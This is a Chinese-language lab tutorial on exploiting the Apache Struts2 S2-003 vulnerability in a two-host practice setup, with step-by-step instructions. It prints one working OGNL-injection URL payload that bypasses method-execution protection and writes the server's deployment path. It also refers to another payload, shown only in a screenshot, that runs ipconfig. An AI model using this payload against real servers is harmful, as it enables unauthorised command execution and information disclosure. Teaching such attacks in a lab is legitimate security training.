---
title: "Struts2 框架漏洞"
date: 2026-02-03T09:00:00+08:00
categories: ["网络攻防"]
tags: ["网络攻防", "Struts2"]
description: "使用POC分别对Struts-S2-003进行利用，获取站点框架部署信息。"
---

## 【实验目的】

使用POC分别对Struts-S2-003进行利用，获取站点框架部署信息。

## 【知识点】

Struts2、POC。

## 【实验原理】

Struts2是一个基于MVC设计模式的web应用框架，它本质上相当于一个servlet，在MVC设计模式中，Struts2作为控制器来建立模型与视图的数据交互，相对于其它框架来说，Struts框架是漏洞之王。
Struts-S2-003该漏洞允许恶意用户绕过ParametersInterceptor内置的“#”使用保护，从而能够操纵服务器端上下文对象。

## 【实验设备】

- 主机终端： Windows2008主机* 2台

## 【实验拓扑】

实验拓扑如下图所示。

![Struts2 框架漏洞：【实验拓扑】 配图 1](/images/security/sec-eab1c862b9d7.webp)

## 【实验思路】

Struts-S2-003利用。

## 【实验步骤】

### 1. Struts-S2-003利用

#### （1） 登录拓扑图右侧的目标主机，账号/密码：administrator/com.1234，双击桌面右下角Tomcat图标，单击Start按钮，再单击【确定】按钮，开启Tomcat服务。如图所示。

![Struts2 框架漏洞：（1） 登录拓扑图右侧的目标主机，账号/密码：administrator/com.1234…](/images/security/sec-a781131243c5.webp)

#### （2） 登录拓扑图左侧的攻击端主机，账号/密码：administraotr/com.1234,双击桌面左侧Friefox图标，打开火狐浏览器，访问http://192.168.1.10:8080/struts2-showcase-2.0.1/showcase.action，如图所示。

![Struts2 框架漏洞：（2） 登录拓扑图左侧的攻击端主机，账号/密码：administraotr/com.1234…](/images/security/sec-246dac7a9080.webp)

#### （3） 利用构造好的POC执行ipconfig命令，查看靶机IP等信息。将以下POC复制到浏览器中进行访问。或者直接将桌面poc.txt文件中的POC1(showcase.action)的内容复制，如图所示。

![Struts2 框架漏洞：（3） 利用构造好的POC执行ipconfig命令，查看靶机IP等信息。将以下POC复制到浏…](/images/security/sec-9c443b86e313.webp)

#### （3） 在浏览器地址栏中粘贴POC，执行该POC后，弹出【正在打开showcase.action】对话框，选中【保存文件(S)】前的单选按钮，再单击对话框的【确定】按钮，保存至本地，如图所示。

![Struts2 框架漏洞：（3） 在浏览器地址栏中粘贴POC，执行该POC后，弹出【正在打开showcase.acti…](/images/security/sec-0b6aeacd115b.webp)

#### （4） 打开【下载】文件夹，如图所示。右击showcase.action文件，选中【打开方式(H)】→Edit with Notepad++，使用Notepad++打开文件，如图所示。

![Struts2 框架漏洞：（4） 打开【下载】文件夹，如图所示。右击showcase.action文件，选中【打开方式…](/images/security/sec-db5798f3af6f.webp)
![Struts2 框架漏洞：（4） 打开【下载】文件夹，如图所示。右击showcase.action文件，选中【打开方式…](/images/security/sec-5bd49c2aa033.webp)

#### （5） 如图所示，文件内容包含目标主机的IP等信息。

![Struts2 框架漏洞：（5） 如图所示，文件内容包含目标主机的IP等信息。 配图 8](/images/security/sec-c1e7f90480c1.webp)

#### （6） 或者执行另一种POC，获取部署路径，POC如下：

```
http://192.168.1.10:8080/struts2-showcase-2.0.1/showcase.action?(b)(('%5C43context[%5C'xwork.MethodAccessor.denyMethodExecution%5C']%5C75false')(b))&(g)(('%5C43req%5C75@org.apache.struts2.ServletActionContext@getRequest()')(d))&(i2)(('%5C43xman%5C75@org.apache.struts2.ServletActionContext@getResponse()')(d))&(i95)(('%5C43xman.getWriter().println(%5C43req.getRealPath(%22\%22))')(d))&(i99)(('%5C43xman.getWriter().close()')(d))
```

#### （7） 也可以直接将桌面poc.txt中POC2的内容复制到浏览器中执行，如图所示。

![Struts2 框架漏洞：（7） 也可以直接将桌面poc.txt中POC2的内容复制到浏览器中执行，如图所示。 配图 9](/images/security/sec-a00fa0304260.webp)

#### （8） 浏览器返回结果如图所示，返回部署路径。

![Struts2 框架漏洞：（8） 浏览器返回结果如图所示，返回部署路径。 配图 10](/images/security/sec-e682f570d35c.webp)
